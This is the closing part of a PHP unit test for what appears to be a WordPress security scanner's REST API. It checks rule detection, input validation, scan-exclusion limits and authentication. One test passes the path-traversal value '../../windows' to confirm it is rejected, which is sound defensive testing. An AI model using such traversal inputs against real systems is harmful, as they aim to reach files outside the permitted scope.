		$this->assertSame( 'AL-PHP-101', $this->call( 'POST', '/scanner/test', [ 'code' => $code ] )->get_data()['hits'][0]['rule_id'] );
		$this->assertSame( 404, $this->call( 'POST', '/scanner/rules/NOPE', [ 'enabled' => true ] )->get_status() );
		$this->assertSame( 400, $this->call( 'POST', '/scanner/start', [ 'mode' => 'custom', 'paths' => [ '../../windows' ] ] )->get_status() );
		$this->assertSame( 400, $this->call( 'POST', '/scanner/start', [ 'mode' => 'custom', 'paths' => [], 'database' => [] ] )->get_status() );
		try {
			Settings::update( 'scanner', [ 'exclude' => [ 'wp-content' ] ] );
			$this->fail( 'a whole main folder must not be left out' );
		} catch ( InvalidArgumentException $e ) {
			$this->assertStringContainsString( 'wp-content', $e->getMessage() );
		}
		$this->assertSame( 200, $this->call( 'GET', '/scanner' )->get_status() );
		wp_set_current_user( 0 );
		$this->assertSame( 401, $this->call( 'GET', '/scanner' )->get_status() );
	}
}
